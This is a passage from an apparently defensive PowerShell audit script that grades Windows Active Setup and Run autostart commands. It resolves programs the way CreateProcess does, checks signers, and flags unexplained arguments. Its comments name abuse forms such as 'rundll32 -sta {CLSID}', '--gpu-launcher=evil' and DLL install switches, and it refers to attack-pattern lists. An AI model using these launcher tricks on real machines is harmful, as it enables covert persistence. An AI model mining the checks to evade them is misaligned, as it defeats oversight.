    try { $t = [Environment]::ExpandEnvironmentVariables($t) } catch {}
    return $t
}

# PURE. The path one CreateProcess try names: a forward slash is a separator
# to Windows, and .exe is added when the last name has no extension (a name
# that ends in a period has one, an empty one).
function Get-TryPath {
    param([string]$Prefix)
    $t = ([string]$Prefix).Replace('/', '\')
    if (-not (Get-WinLeaf $t).Contains('.')) { $t = $t + '.exe' }
    return $t
}

# PURE. A normalised path with the trailing spaces of its FOLDER names
# removed. Windows keeps such a space when it looks a folder up (Microsoft,
# "File path formats on Windows systems": only the end of a path is trimmed),
# so "<name> /switch" read as a path names a folder "<name> ". Should any
# layer drop the space after all, the folder is "<name>": both readings are
# tried, and "nothing runs" is said only when neither is there.
function Get-SpaceTrimmedPath {
    param([string]$Path)
    $p = [string]$Path
    if ($p -cnotmatch '^[A-Za-z]:\\') { return $p }
    $segs = @($p.Substring(3) -csplit '\\')
    $keep = New-Object System.Collections.Generic.List[string]
    for ($i = 0; $i -lt $segs.Count; $i++) {
        $seg = [string]$segs[$i]
        if ($i -lt $segs.Count - 1) { $seg = $seg.TrimEnd(' ') }
        if ($seg.Length -gt 0) { $keep.Add($seg) }
    }
    return ($p.Substring(0, 2) + '\' + ($keep.ToArray() -join '\'))
}

# PURE (the disk only through Get-FileFacts and Find-OnSearchPath). The
# program a command line runs, found the way CreateProcess finds it: every
# whitespace-separated prefix in turn, the first that exists. Returns @{
#   Shape  found | notfound | notlocal | relative | none
#   Program, Facts, Rest (what follows the program)
#   At     which reading was found (0 = the first word, or the quoted name)
#   Quoted the program was written in quotes
#   Bare   the first word has no folder
#   Twin   for a name without a folder: the same name in the OTHER of the
#          Windows folder and System32 (which one runs depends on what starts
#          the command)
#   Tried  every place looked and found absent, in order
#   Named  the place a reader would call "the program" (for the message)
#   Unsure a reading of the line that this check may not open, or a file by
#          the name as written (no .exe added): "nothing runs" cannot be said
#   Truncated  the line has more words than are tried
#   First  the first try, as text
#   Full   the program was written with its drive, folders and extension }
# HOW WINDOWS STARTS A STUBPATH IS NOT MEASURED. These are CreateProcess's
# rules. Should it go through the shell instead, other files could answer to
# the same line (a .com or .bat beside the .exe, an App Paths entry); the
# header and THREAT_MODEL say so, and [OK] is given only to a line whose
# program is written with its full path and found at its first reading.
function Resolve-StubProgram {
    param([string]$Line, [scriptblock]$Probe, [scriptblock]$DriveKind, [scriptblock]$Which, [string]$SystemRoot, [string]$SystemDrive)
    $out = @{ Shape = 'none'; Program = ''; Facts = $null; Rest = ''; At = -1; Quoted = $false; Bare = $false; Twin = ''
              Tried = @(); Named = ''; Unsure = ''; UnsureIsFile = $false; Truncated = $false; First = ''; Full = $false }
    $l = ([string]$Line).Trim(' ', "`t")
    if ($l.Length -eq 0) { return $out }
    $cands = New-Object System.Collections.Generic.List[object]
    if ($l[0] -ceq [char]34) {
        $end = Get-IndexOf $l '"' 1
        if ($end -lt 2) { return $out }
        $q = $l.Substring(1, $end - 1)
        if ($q.Trim(' ', "`t").Length -eq 0) { return $out }
        $cands.Add(@{ Pre = $q; Rest = $l.Substring($end + 1); ArgLike = $false })
        $out.Quoted = $true
    } else {
        $tries = @(Get-CreateProcessTries $l)
        if ($tries.Count -ge $script:MaxTries) { $out.Truncated = $true }
        foreach ($t in $tries) {
            $try = [string]$t.Try
            $pre = $try
            if (-not (Test-Starts $l $try)) { $pre = $try.Substring(0, [Math]::Max(0, $try.Length - 4)) }
            $cands.Add(@{ Pre = $pre; Rest = $l.Substring([Math]::Min($pre.Length, $l.Length)); ArgLike = [bool]$t.ArgLike })
        }
    }
    if ($cands.Count -eq 0) { return $out }
    $out.First = Get-TryPath ([string]$cands[0].Pre)
    $out.Bare = (-not $out.First.Contains('\'))
    $out.Shape = 'notfound'
    $tried = New-Object System.Collections.Generic.List[string]
    $named = ''; $lastPlain = ''; $sawArg = $false
    $sys32 = Join-WinPath $SystemRoot 'System32'
    for ($i = 0; $i -lt $cands.Count; $i++) {
        $c = $cands[$i]
        $asIs = ([string]$c.Pre).Replace('/', '\')
        $written = $asIs
        $text = Get-TryPath ([string]$c.Pre)
        if ($c.ArgLike) { $sawArg = $true }
        $path = ''
        if ($text -cmatch '^\\\\') {
            if ($i -eq 0) { $out.Shape = 'notlocal'; $out.Program = $text }
            break
        }
        if ($text -cmatch '^[A-Za-z]:\\') { $path = $text }
        elseif ($text -cmatch '^\\') { $path = $SystemDrive.TrimEnd('\') + $text; $asIs = $SystemDrive.TrimEnd('\') + $asIs }
        elseif ($text.Contains('\')) {
            # A relative path with a folder lands wherever Windows starts the
            # command; this check cannot place it.
            if ($i -eq 0) { $out.Shape = 'relative'; $out.Program = $text }
            break
        } else {
            if (-not (Test-PlainName $text)) {
                if ($i -eq 0) { $out.Shape = 'notlocal'; $out.Program = $text }
                break
            }
            $w = Find-OnSearchPath $text $Which
            if ($w.Length -eq 0) { [void]$tried.Add($text); continue }
            $path = $w
            $asIs = ''
            # The same name in the Windows folder AND in System32: the folder
            # of the program that starts the command is searched first, and
            # this check does not know which program that is.
            $wf = Get-AsciiFold (Get-NormalWinPath $w)
            foreach ($other in @((Join-WinPath $sys32 $text), (Join-WinPath $SystemRoot $text))) {
                if (Test-Same (Get-AsciiFold $other) $wf) { continue }
                if ((Test-Same $wf (Get-AsciiFold (Join-WinPath $sys32 $text))) -or (Test-Same $wf (Get-AsciiFold (Join-WinPath $SystemRoot $text)))) {
                    $fo = Get-FileFacts $other $Probe $DriveKind
                    if (Test-Present $fo) { $out.Twin = [string]$fo.RealPath }
                }
            }
        }
        $f = Get-FileFacts $path $Probe $DriveKind
        $real = [string]$f.RealPath
        if ($f.State -eq 'absent' -or $f.State -eq 'dir') {
            # The same reading without a folder name's trailing space.
            $alt = Get-SpaceTrimmedPath $real
            if (-not (Test-Same $alt $real)) {
                $fa = Get-FileFacts $alt $Probe $DriveKind
                if ($fa.State -eq 'absent' -or $fa.State -eq 'dir') { [void]$tried.Add([string]$fa.RealPath) }
                else { $f = $fa; $real = [string]$fa.RealPath }
            }
        }
        if ($f.State -eq 'reparse') {
            $out.Shape = 'notlocal'; $out.Program = $real; $out.Facts = $f
            break
        }
        if ($f.State -eq 'notlocal') {
            if ($i -eq 0) { $out.Shape = 'notlocal'; $out.Program = $real; $out.Facts = $f; break }
            # A longer reading of the line. One no file can have is not a
            # program; one that could exist but may not be opened (a stream,
            # a device) is a place Windows might still run something from.
            if (Test-ImpossibleName $real) { break }
            if ($out.Unsure.Length -eq 0) { $out.Unsure = $real }
            continue
        }
        if ($f.State -eq 'absent' -or $f.State -eq 'dir') {
            [void]$tried.Add($real)
            if (-not $sawArg) {
                $lastPlain = $real
                if ($named.Length -eq 0 -and (Get-WinLeaf $asIs).Contains('.')) { $named = $real }
            }
            # ".exe" was added to a name written without one. A FILE by the
            # name as written is not what CreateProcess runs, but if Windows
            # starts the command another way it might be: with one there,
            # "nothing runs" is not said.
            if ($asIs.Length -gt 0 -and -not (Test-Same (Get-AsciiFold $asIs) (Get-AsciiFold $text))) {
                $fb = Get-FileFacts $asIs $Probe $DriveKind
                if ((Test-Present $fb) -and $out.Unsure.Length -eq 0) { $out.Unsure = [string]$fb.RealPath; $out.UnsureIsFile = $true }
            }
            continue
        }
        $out.Shape = 'found'; $out.Program = $real; $out.Facts = $f; $out.Rest = [string]$c.Rest; $out.At = $i
        # Written with its drive, its folders and its extension.
        $out.Full = (($written -cmatch '^[A-Za-z]:\\') -and (Test-Same $written $text))
        break
    }
    $out.Tried = @($tried.ToArray())
    if ($named.Length -eq 0) { $named = $lastPlain }
    if ($named.Length -eq 0 -and $tried.Count) { $named = $tried[$tried.Count - 1] }
    if ($named.Length -eq 0) { $named = $out.First }
    $out.Named = $named
    return $out
}

# PURE. What a program is, for this check.
#   Kind     scripthost | interpreter | vendor            (any signer)
#            stock-inert | stock-rundll | stock-regsvr | stock-msi | ms-other
#   Renamed  a Microsoft file whose own version resource names another
#            program: a host (cmd.exe as helper.exe) anywhere, or any other
#            name on a file at one of the known places.
#   Sure     the file IS the program its place and name say: signed by its
#            maker and built under that name. [OK] needs it.
# MEASURED on the runner 2026-11-28: the System32 programs are built under
# their own names; Edge's installer as 'setup.exe'; Chrome's chrmstp.exe
# carries no built-in name at all. Windows Mail is RECALLED.
function Get-ProgramClass {
    param([string]$Path, $Facts, [string]$SystemRoot)
    $pf = Get-AsciiFold ([string]$Path)
    $leaf = Get-WinLeaf $pf
    $orig = Get-BuiltName $Facts
    $ms = Test-MicrosoftSigner ([string]$Facts.CN)
    $out = @{ Leaf = $leaf; Original = $orig; Renamed = $false; Sure = $false; Kind = 'vendor' }
    $inSys = Test-InSystemDir $Path $SystemRoot
    $drive = (Get-AsciiFold $SystemRoot).Substring(0, 2)
    # What follows "<drive>\program files\" or "...\program files (x86)\".
    $under = ''
    foreach ($p in @('\program files\', '\program files (x86)\')) {
        if (Test-Starts $pf ($drive + $p)) { $under = $pf.Substring(($drive + $p).Length) }
    }
    $isEdge = ($under -cmatch '^microsoft\\edge(?: beta| dev)?\\application\\[0-9.]+\\installer\\setup\.exe\z')
    $isMail = (Test-Same $under 'windows mail\winmail.exe')
    $isChrome = ($under -cmatch '^google\\chrome\\application\\[0-9.]+\\installer\\chrmstp\.exe\z')
    $nameOk = ($orig.Length -gt 0 -and (Test-Same $orig $leaf))
    if ($ms -and $orig.Length -gt 0 -and -not (Test-Same $orig $leaf) -and ($inSys -or $isEdge -or $isMail -or (Test-InList $orig $script:HostLeaves))) {
        $out.Renamed = $true
    }
    if ((Test-InList $leaf $script:ScriptHostNames) -or (Test-InList $orig $script:ScriptHostNames)) { $out.Kind = 'scripthost'; $out.Sure = ($ms -and $nameOk -and $inSys); return $out }
    if (-not $ms) {
        if (($leaf -cmatch $script:InterpreterRx) -or ($orig -cmatch $script:InterpreterRx)) { $out.Kind = 'interpreter'; return $out }
        if ($isChrome -and (Test-Same ([string]$Facts.CN) 'Google LLC')) {
            if (Test-InList $orig @('', 'chrmstp.exe', 'setup.exe')) { $out.Kind = 'stock-inert'; $out.Sure = $true }
            # Google's signature on another Google program, put where
            # Chrome's installer belongs.
            else { $out.Renamed = $true }
        }
        return $out
    }
    $out.Kind = 'ms-other'
    if ($inSys) {
        if ((Test-Same $leaf 'ie4uinit.exe') -or (Test-Same $leaf 'unregmp2.exe')) { $out.Kind = 'stock-inert' }
        elseif (Test-Same $leaf 'rundll32.exe') { $out.Kind = 'stock-rundll' }
        elseif (Test-Same $leaf 'regsvr32.exe') { $out.Kind = 'stock-regsvr' }
        elseif (Test-Same $leaf 'msiexec.exe') { $out.Kind = 'stock-msi' }
        $out.Sure = $nameOk
        return $out
    }
    if ($isEdge -or $isMail) { $out.Kind = 'stock-inert'; $out.Sure = $nameOk }
    return $out
}

# PURE. The arguments of a command line, split the way Windows splits them
# (spaces and tabs outside double quotes). Not Ok when a quote is left open
# or there are more than any setup command carries.
function Get-ArgTokens {
    param([string]$Rest)
    $r = [string]$Rest
    $out = @{ Ok = $true; Why = ''; Tokens = @() }
    if ((($r.Length - $r.Replace('"', '').Length) % 2) -ne 0) { $out.Ok = $false; $out.Why = 'a quote that is never closed'; return $out }
    $list = New-Object System.Collections.Generic.List[object]
    foreach ($m in [regex]::Matches($r, '(?:[^ \t"]+|"[^"]*")+')) {
        $list.Add(@{ Text = $m.Value.Replace('"', ''); Quoted = $m.Value.Contains('"'); Index = $m.Index })
        if ($list.Count -gt $script:MaxArgTokens) { $out.Ok = $false; $out.Why = "more than $($script:MaxArgTokens) arguments"; return $out }
    }
    $out.Tokens = @($list.ToArray())
    return $out
}

# PURE. The first argument that is not a plain switch, a switch with a plain
# value, or a plain word -- or '' when all are. This is all the check can
# say about arguments whose program it does not know: it cannot tell what a
# path, a number, an address or a quoted string will be used for.
function Get-UnaccountedArg {
    param([string]$Rest)
    $t = Get-ArgTokens $Rest
    if (-not $t.Ok) { return [string]$t.Why }
    foreach ($k in @($t.Tokens)) {
        $x = [string]$k.Text
        if ($k.Quoted -or -not (($x -cmatch $script:RxSwitch) -or ($x -cmatch $script:RxWord))) {
            if ($x.Length -eq 0) { return '""' }
            return $x
        }
    }
    return ''
}

# PURE. For a program this check does not know: the first argument that is
# not a plain switch, a switch with a plain value ("--channel=stable"), or a
# plain word directly after a bare switch ("--enc utf8", read as its value)
# -- or '' when all are. A word on its own is where a tool takes what to do
# or where to connect ("tunnel run <name>", a host), so it is not accounted
# for.
function Get-UnaccountedVendorArg {
    param([string]$Rest)
    $t = Get-ArgTokens $Rest
    if (-not $t.Ok) { return [string]$t.Why }
    $afterBare = $false
    foreach ($k in @($t.Tokens)) {
        $x = [string]$k.Text
        if (-not $k.Quoted -and $x -cmatch $script:RxSwitch) { $afterBare = ($x -cmatch $script:RxPlainSwitch); continue }
        if (-not $k.Quoted -and $afterBare -and $x -cmatch $script:RxWord) { $afterBare = $false; continue }
        if ($x.Length -eq 0) { return '""' }
        return $x
    }
    return ''
}

# PURE. "<dll>,<entry point>" as rundll32 reads it (Microsoft, "RunOnce
# Registry Key": Rundll32[.exe] DllName,EntryPoint[Arguments] -- no other
# comma in DllName, default extension .dll, a space before the arguments).
# The DLL is a quoted string, or runs to the first comma and holds no space;
# the entry point is a name. Tail is whatever follows: text handed to the
# entry point, and the entry points that take something (LaunchApplication,
# RegisterOCX, Control_RunDLL <cpl> ...) run it.
function Get-DllSpec {
    param([string]$Spec)
    $s = ([string]$Spec).Trim(' ', "`t")
    $out = @{ Ok = $false; Dll = ''; Export = ''; Tail = '' }
    $m = [regex]::Match($s, '^"([^"]+)"[ \t]*,[ \t]*([^ \t,]+)[ \t]*(.*)\z')
    if (-not $m.Success) { $m = [regex]::Match($s, '^([^ \t,"]+),[ \t]*([^ \t,]+)[ \t]*(.*)\z') }
    if (-not $m.Success) { return $out }
    if ($m.Groups[2].Value -cnotmatch $script:RxExport) { return $out }
    $out.Ok = $true
    $out.Dll = $m.Groups[1].Value.Trim(' ', "`t")
    $out.Export = $m.Groups[2].Value
    $out.Tail = $m.Groups[3].Value.Trim(' ', "`t")
    return $out
}

# PURE. Can every argument of a known setup program be accounted for?
# Returns @{ Ok; Why (the text that could not be); Files = @( @{ Text; Dll;
# Must } ) still to be verified; ByCode (msiexec named a product code); Log
# (a log file msiexec is told to write: a destination, not something it
# runs); Known (the line is one Windows, Edge or Chrome keeps -- still
# subject to the files verifying) }.
function Get-StockArgAccount {
    param([string]$Kind, [string]$Rest, [string]$Leaf = '')
    $out = @{ Ok = $true; Why = ''; Files = @(); ByCode = $false; Log = ''; Known = $false }
    $files = New-Object System.Collections.Generic.List[object]
    $t = Get-ArgTokens $Rest
    if (-not $t.Ok) { $out.Ok = $false; $out.Why = [string]$t.Why; return $out }
    $tokens = @($t.Tokens)
    if ($Kind -eq 'stock-inert') {
        $bad = Get-UnaccountedArg $Rest
        if ($bad.Length -gt 0) { $out.Ok = $false; $out.Why = $bad; return $out }
        $known = @(Get-KnownArgs $Leaf)
        $all = ($tokens.Count -gt 0)
        foreach ($k in $tokens) { if (-not (Test-InList (Get-AsciiFold ([string]$k.Text)) $known)) { $all = $false } }
        $out.Known = $all
        return $out
    }
    if ($Kind -eq 'stock-rundll') {
        # No switch before the DLL: `rundll32 -sta {CLSID}` runs whatever COM
        # object that class id names.
        $spec = ([string]$Rest).Trim(' ', "`t")
        $d = Get-DllSpec $spec
        if (-not $d.Ok) { $out.Ok = $false; $out.Why = $(if ($spec.Length -gt 0) { $spec } else { 'no DLL' }); return $out }
        $dllLeaf = Get-AsciiFold (Get-WinLeaf (([string]$d.Dll).Replace('/', '\')))
        if (-not $dllLeaf.Contains('.')) { $dllLeaf = $dllLeaf + '.dll' }
        $key = $dllLeaf + '|' + [string]$d.Export + '|' + ((@(([string]$d.Tail) -csplit '[ \t]+') | Where-Object { $_.Length -gt 0 }) -join ' ')
        $out.Known = (Test-InList $key $script:KnownDllCalls)
        # Text after an entry point is handed to it. Only a known line may
        # carry any.
        if (([string]$d.Tail).Length -gt 0 -and -not $out.Known) { $out.Ok = $false; $out.Why = [string]$d.Tail; return $out }
        $files.Add(@{ Text = [string]$d.Dll; Dll = $true; Must = (([string]$d.Tail).Length -gt 0) })
        $out.Files = @($files.ToArray())
        return $out
    }
    if ($Kind -eq 'stock-regsvr') {
        $sw = New-Object System.Collections.Generic.List[string]
        $valued = ''
        foreach ($k in $tokens) {
            $x = [string]$k.Text
            if (-not $k.Quoted -and $x -cmatch $script:RxPlainSwitch) { $sw.Add((Get-AsciiFold $x)); continue }
            # /i:<text> is handed to the DLL's own install routine.
            if (-not $k.Quoted -and $x -cmatch $script:RxSwitch) { $sw.Add((Get-AsciiFold $x)); if ($valued.Length -eq 0) { $valued = $x }; continue }
            if ($x -cmatch '^[-/]') { $out.Ok = $false; $out.Why = $x; return $out }
            $files.Add(@{ Text = $x; Dll = $true; Must = $false })
        }
        if ($files.Count -eq 0) { $out.Ok = $false; $out.Why = 'no DLL'; return $out }
        if ($files.Count -eq 1) {
            $dllLeaf = Get-AsciiFold (Get-WinLeaf (([string]$files[0].Text).Replace('/', '\')))
            if (-not $dllLeaf.Contains('.')) { $dllLeaf = $dllLeaf + '.dll' }
            # Sorted by character code, not by the machine's language rules.
            $swl = [string[]]@($sw.ToArray())
            [Array]::Sort($swl, [StringComparer]::Ordinal)
            $out.Known = (Test-InList ($dllLeaf + '|' + ($swl -join ' ')) $script:KnownRegsvr)
        }
        if ($valued.Length -gt 0 -and -not $out.Known) { $out.Ok = $false; $out.Why = $valued; return $out }
        if ($out.Known) { $files[0].Must = $true }
        $out.Files = @($files.ToArray())
        return $out
    }
    if ($Kind -eq 'stock-msi') {
        for ($i = 0; $i -lt $tokens.Count; $i++) {
            $k = $tokens[$i]
            $x = [string]$k.Text
            if (-not $k.Quoted -and (Get-AsciiFold $x) -cmatch $script:RxMsiLog) {
                # The next argument is where the log goes.
                if ($i + 1 -ge $tokens.Count -or $out.Log.Length -gt 0) { $out.Ok = $false; $out.Why = $x; return $out }
                $i++
                $out.Log = [string]$tokens[$i].Text
                continue
            }
            if ($x -cmatch $script:RxGuid -or $x -cmatch $script:RxSwitchGuid) { $out.ByCode = $true; continue }
            if (-not $k.Quoted -and $x -cmatch $script:RxMsiSwitch) { continue }
            # A package or a patch. A transform (.mst) can rewrite a signed
            # package, and a PROPERTY=value is handed to the package's own
            # actions: neither is accounted for.
            if ($x -cnotmatch '^[-/]' -and (Get-AsciiFold $x) -cmatch '\.(msi|msp)\z') { $files.Add(@{ Text = $x; Dll = $false; Must = $false }); continue }
            $out.Ok = $false; $out.Why = $x; return $out
        }
        if ($files.Count -eq 0 -and -not $out.ByCode) { $out.Ok = $false; $out.Why = $(if ($tokens.Count) { 'no package' } else { 'no arguments' }); return $out }
        $out.Files = @($files.ToArray())
        return $out
    }
    $out.Ok = $false; $out.Why = 'an unknown kind of program'
    return $out
}

# PURE (the disk only through Get-FileFacts and Find-OnSearchPath). A file a
# known setup program is handed: Get-FileFacts' answer for the file Windows
# would load, or a State of 'relative' (a path this check cannot place),
# 'unplaced' (a name without a folder that is nowhere on the search path) or
# 'notlocal'. A DLL named without an extension is loaded as <name>.dll (the
# loader adds it; Microsoft documents the same default for rundll32), so that
# file is the one judged -- never a file by the bare name beside it. A name
# with no folder is looked for beside the program, in System32, then on the
# search path.
function Get-HandedFacts {
    param([string]$Text, [bool]$Dll, [string]$HostDir, [scriptblock]$Probe, [scriptblock]$DriveKind, [scriptblock]$Which, [string]$SystemRoot)
    $t = ([string]$Text).Trim(' ', "`t").Replace('/', '\')
    if ($t.Length -eq 0) { return @{ State = 'relative'; RealPath = '' } }
    if ($t -cmatch '^\\') { return @{ State = 'notlocal'; RealPath = $t } }
    $name = $t
    if ($Dll -and -not (Get-WinLeaf $t).Contains('.')) { $name = $t + '.dll' }
    $cands = New-Object System.Collections.Generic.List[string]
    $bare = $false
    if ($t -cmatch '^[A-Za-z]:\\') { $cands.Add($name) }
    elseif ($t.Contains('\')) { return @{ State = 'relative'; RealPath = $t } }
    else {
        $bare = $true
        if (-not (Test-PlainName $name)) { return @{ State = 'notlocal'; RealPath = $t } }
        if ($HostDir.Length -gt 0) { $cands.Add((Join-WinPath $HostDir $name)) }
        $cands.Add((Join-WinPath (Join-WinPath $SystemRoot 'System32') $name))
    }
    $first = $null
    foreach ($c in $cands) {
        $f = Get-FileFacts $c $Probe $DriveKind
        if ($null -eq $first) { $first = $f }
        if (-not ($f.State -eq 'absent' -or $f.State -eq 'dir')) { return $f }
    }
    if ($bare) {
        # The search path is asked only when the name is in neither place:
        # a lookup that was not needed must not report folders it skipped.
        $w = Find-OnSearchPath $name $Which
        if ($w.Length -gt 0) {
            $f = Get-FileFacts $w $Probe $DriveKind
            if (-not ($f.State -eq 'absent' -or $f.State -eq 'dir')) { return $f }
        }
    }
    # A name without a folder that is nowhere: wherever on the search path a
    # file by that name is put later, it would be loaded.
    if ($bare) { return @{ State = 'unplaced'; RealPath = $name } }
    if ($null -eq $first) { return @{ State = 'relative'; RealPath = $t } }
    return $first
}

# PURE. The folders the per-user variables in a StubPath stand for, on this
# account. A path under one of them is a different file for every user.
function Get-PerUserRoots {
    param([string]$Raw)
    $roots = New-Object System.Collections.Generic.List[string]
    foreach ($m in [regex]::Matches((Get-AsciiFold ([string]$Raw)), '%([a-z_][a-z0-9_]*)%')) {
        $name = $m.Groups[1].Value
        $src = ''
        if ((Test-Same $name 'userprofile') -or (Test-Same $name 'username')) { $src = 'USERPROFILE' }
        elseif (Test-Same $name 'appdata') { $src = 'APPDATA' }
        elseif (Test-Same $name 'localappdata') { $src = 'LOCALAPPDATA' }
        elseif (Test-Same $name 'homepath') { $src = 'HOMEPATH' }
        if ($src.Length -eq 0) { continue }
        $v = Get-AsciiFold ([string][Environment]::GetEnvironmentVariable($src))
        if ($v.Length -ge 6 -and -not (Test-InList $v @($roots.ToArray()))) { $roots.Add($v) }
    }
    return @($roots.ToArray())
}
function Test-PerUserText {
    param([string]$Text, [string[]]$Roots)
    $t = Get-AsciiFold ([string]$Text)
    foreach ($r in @($Roots)) { if ($r -and $t.Contains([string]$r)) { return $true } }
    return $false
}

# A file in this account's own AppData (Local or Roaming), where software
# installed for one user lives (Edge, OneDrive, Slack, Spotify). Only the Run
# part asks, and only for this account's own Run key: a program there in
# another account's key, or in HKLM's, is each user's copy and is named.
function Test-OwnAppData {
    param([string]$P, [string]$ProfileFolded)
    if ($ProfileFolded.Length -lt 6) { return $false }
    $q = Get-AsciiFold (Get-NormalWinPath ([string]$P))
    $base = $ProfileFolded.TrimEnd('\')
    # Where a browser or mail program saves what it was sent (Outlook's
    # attachments are under INetCache\Content.Outlook) is not where software
    # is installed: a program there was opened from a message or a page.
    foreach ($cache in @('\appdata\local\microsoft\windows\inetcache\', '\appdata\local\microsoft\windows\temporary internet files\', '\appdata\local\microsoft\olk\attachments\', '\appdata\local\temp\', '\appdata\roaming\microsoft\windows\start menu\programs\startup\')) {
        if (Test-Starts $q ($base + $cache)) { return $false }
    }
    return ((Test-Starts $q ($base + '\appdata\local\')) -or (Test-Starts $q ($base + '\appdata\roaming\')))
}

# PURE. Run only: the first argument that is not a plain switch (-x, --x-y,
# /x: no value, no word after it -- quotes around one change nothing the
# program sees), or that is a
# switch which weakens a browser or opens it to another program. '' when
# every argument is a plain switch. The owner's rule (2026-12-12): another
# vendor's program, or one of Microsoft's applications, is listed only when
# it is handed nothing but plain switches -- a value (--gpu-launcher=evil,
# --proxy-server=host) is something this check cannot account for.
function Get-NonPlainSwitch {
    param([string]$Rest)
    $t = Get-ArgTokens $Rest
    if (-not $t.Ok) { return [string]$t.Why }
    foreach ($k in @($t.Tokens)) {
        $x = [string]$k.Text
        if ($x.Length -eq 0) { return '""' }
        # Chromium's own autostart lines end in /prefetch:<digit> (a
        # prefetch slot): that exact form only.
        if ($x -cmatch '^/prefetch:[0-9]\z') { continue }
        if ($x -cnotmatch $script:RxPlainSwitch) { return $x }
        $name = [regex]::Replace((Get-AsciiFold $x), '^(?:-{1,2}|/)', '')
        if (Test-InList $name $script:RunDeniedSwitches) { return $x }
    }
    return ''
}

# PURE. One Active Setup command, graded as if it were switched on. Returns
# @{ Sev; Tier; Line; File } -- Tier is known | listed | raised; File is the
# program when it is a local file that exists (for the "when:" line). Every
# WARNING and CRITICAL line begins "Active Setup '<component>' StubPath",
# "... runs" or "... names": tests\assert_printed_findings_raised.ps1 and
# tools\top_findings.ps1 match on that.
function Get-StubGrade {
    param([string]$Component, [string]$Stub, [scriptblock]$Probe, [scriptblock]$DriveKind, [scriptblock]$Which,
          [string]$SystemRoot = $env:SystemRoot, [string]$SystemDrive = '', [string]$Shown = '', [int]$Depth = 0, [hashtable]$Source = $null)
    if ($SystemDrive.Length -eq 0) { $SystemDrive = $SystemRoot.Substring(0, 2) }
    # Active Setup's words unless a source descriptor gives others (the Run
    # part passes one, from Get-RunReport): the same judgement, its own words.
    $label = "Active Setup '$Component'"
    $lf = $label + ' StubPath'
    $tail = "at every user's next sign-in"
    $tech = '(T1547.014)'
    $none = 'no setup command'; $use = 'Active Setup use'; $onRecord = 'Windows, Edge or Chrome'
    $argOnly = $true; $srcKnown = @(); $perUserOk = $false; $msListed = $false; $ownProfile = ''; $ownTable = $true; $switchesOnly = $false
    if ($null -ne $Source) {
        $label = [string]$Source.Label; $lf = $label; $tail = [string]$Source.Tail; $tech = [string]$Source.Tech
        $none = [string]$Source.None; $use = [string]$Source.Use; $onRecord = [string]$Source.OnRecord
        $argOnly = $false; $srcKnown = @($Source.Known); $perUserOk = [bool]$Source.PerUserOk; $msListed = [bool]$Source.MsListed
        $ownProfile = Get-AsciiFold ([string]$Source.ProfileRoot)
        # A source with its own table: Active Setup's lines (ie4uinit,
        # IEHardenUser, Edge's setup) clear nothing there, and its plain
        # switches are the only arguments that list a line.
        $ownTable = $false; $switchesOnly = [bool]$Source.SwitchesOnly
    }
    # The raw text decides what runs (a doubled space in a folder name is
    # part of the name); the cleaned form is only for display.
    $raw = ([string]$Stub).Trim(' ', "`t", "`r", "`n")
    $s = $Shown
    if ($s.Length -eq 0) { $s = Get-CleanText $raw }
    if ($raw.Length -gt $script:MaxStubLength) {
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $lf is $($raw.Length) characters long -- not parsed; $none needs that. It begins: $($s.Substring(0, [Math]::Min(120, $s.Length))) $tech." }
    }
    $x = Expand-StubText $raw
    if ($x.Length -gt $script:MaxStubLength) {
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $lf grows to $($x.Length) characters once its %variables% are filled in -- not parsed; $none needs that. It begins: $($s.Substring(0, [Math]::Min(120, $s.Length))) $tech." }
    }
    if ($x -cmatch '[\x00-\x08\x0A-\x1F\x7F]') {
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $lf holds a line break or another control character, which $none does -- not parsed: $s $tech." }
    }
    $xf = Get-AsciiFold $x
    $pu = @(Get-PerUserRoots $raw)
    # Windows' own two argument-only entries, by exact text: nothing runs
    # unless a file by that name is where Windows would look.
    if ($argOnly -and $Depth -eq 0 -and (Test-InList $raw $script:StockArgOnly)) {
        $where = ''; $g = $null
        if (Test-Starts $raw '/') {
            $where = $SystemDrive.TrimEnd('\') + '\' + $raw.TrimStart('/') + '.exe'
            $g = Get-FileFacts $where $Probe $DriveKind
        } else {
            $where = $raw + '.exe'
            $w = Find-OnSearchPath $where $Which
            if ($w.Length -gt 0) { $g = Get-FileFacts $w $Probe $DriveKind }
        }
        if ($null -ne $g -and (Test-Present $g)) {
            return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $lf names no program, only arguments ($s), and Windows would find $(Get-CleanText ([string]$g.RealPath)) for it: that file runs $tail -- read what it is $tech." }
        }
        return @{ Sev = 'OK'; Tier = 'listed'; File = ''; Line = "[INFO] $lf names no program, only arguments ($s) -- nothing by that name was found where this audit could look from this account (no $where). This exact text is Windows' own entry; another account's own PATH folders are not visible from here." }
    }
    foreach ($rx in $script:ToolContent) {
        if ($xf -cmatch $rx) { return @{ Sev = 'CRITICAL'; Tier = 'raised'; File = ''; Line = "[CRITICAL] $lf carries attack-shaped command content ($rx) and runs ${tail}: $s $tech" } }
    }
    if ($xf -cmatch '(?<![a-z0-9_])(powershell|pwsh)(?![a-z0-9_])') {
        foreach ($rx in $script:PowerShellContent) {
            if ($xf -cmatch $rx) { return @{ Sev = 'CRITICAL'; Tier = 'raised'; File = ''; Line = "[CRITICAL] $lf carries attack-shaped command content ($rx) and runs ${tail}: $s $tech" } }
        }
    }
    # An address where a program belongs: CreateProcess cannot run it, but a
    # shell would open it.
    if ((Get-AsciiFold (Get-FirstToken $x)) -cmatch '^[a-z][a-z0-9+-]{1,15}:(?://|[^\\/])') {
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $lf names an address, not a program: $s -- if Windows hands it to the shell it is opened $tail $tech." }
    }
    $r = Resolve-StubProgram -Line $x -Probe $Probe -DriveKind $DriveKind -Which $Which -SystemRoot $SystemRoot -SystemDrive $SystemDrive
    $p = [string]$r.Program
    $pv = Get-CleanText $p
    $f = $r.Facts
    $cls = $null
    if ($r.Shape -eq 'found' -and $f.State -eq 'signed') { $cls = Get-ProgramClass -Path $p -Facts $f -SystemRoot $SystemRoot }
    # msiexec is told where to write its log: a destination, not something it
    # runs, so a log under %TEMP% is not "a file in a staging path".
    $acct = $null; $skip = ''
    if ($null -ne $cls -and (Test-InList ([string]$cls.Kind) @('stock-inert', 'stock-rundll', 'stock-regsvr', 'stock-msi'))) {
        $acct = Get-StockArgAccount -Kind ([string]$cls.Kind) -Rest ([string]$r.Rest) -Leaf ([string]$cls.Leaf)
